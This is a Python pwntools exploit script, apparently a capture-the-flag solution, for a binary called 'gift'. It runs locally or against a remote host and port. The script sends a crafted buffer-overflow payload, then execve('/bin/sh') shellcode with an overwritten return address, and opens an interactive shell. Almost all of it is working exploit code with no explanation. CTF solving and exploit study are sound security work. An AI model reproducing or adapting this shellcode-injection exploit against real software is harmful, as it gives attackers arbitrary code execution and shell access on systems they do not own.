#!/usr/bin/env python3
from pwn import *

exe = ELF('./gift', checksec=False)
# libc = ELF('./libc.so.6', checksec=False)
# ld = ELF('./ld-linux-x86-64.so.2', checksec=False)
context.binary = exe
context.arch = 'amd64'

info = lambda msg: log.info(msg)
s = lambda data, proc=None: proc.send(data) if proc else p.send(data)
sa = lambda msg, data, proc=None: proc.sendafter(msg, data) if proc else p.sendafter(msg, data)
sl = lambda data, proc=None: proc.sendline(data) if proc else p.sendline(data)
sla = lambda msg, data, proc=None: proc.sendlineafter(msg, data) if proc else p.sendlineafter(msg, data)
sn = lambda num, proc=None: proc.send(str(num).encode()) if proc else p.send(str(num).encode())
sna = lambda msg, num, proc=None: proc.sendafter(msg, str(num).encode()) if proc else p.sendafter(msg, str(num).encode())
sln = lambda num, proc=None: proc.sendline(str(num).encode()) if proc else p.sendline(str(num).encode())
slna = lambda msg, num, proc=None: proc.sendlineafter(msg, str(num).encode()) if proc else p.sendlineafter(msg, str(num).encode())

def GDB():
    if not args.REMOTE:
        gdb.attach(p, gdbscript="""
            b *main
            
        """)
        

if args.REMOTE:
    p = remote('62.171.183.36',33971)
else:
    p = process(exe.path)

GDB()
    
#mprotect()
payload = b'A'*0x34
payload += b'\x0a\x00'
payload = payload.ljust(0x7d)
payload += p64(0x7)
payload = payload.ljust(0xc9)
payload += p64(0x10)
payload = payload.ljust(0xed)
payload += p64(0x400000)
payload = payload.ljust(0x100,b'B')
payload += p64(0x400b00)
payload += p64(0x000000000040100b) 

s(payload)

shellcode= asm('''
    mov rdi,0x0000000000400a40
    mov rax, 0x3b
    xor rdx,rdx
    xor rsi,rsi
    syscall
    ''')
payload = shellcode.ljust(0x40) +b'/bin/sh\x00'
payload = payload.ljust(0x108)
payload += p64(0x400a00)
input()

s(payload)
p.interactive()
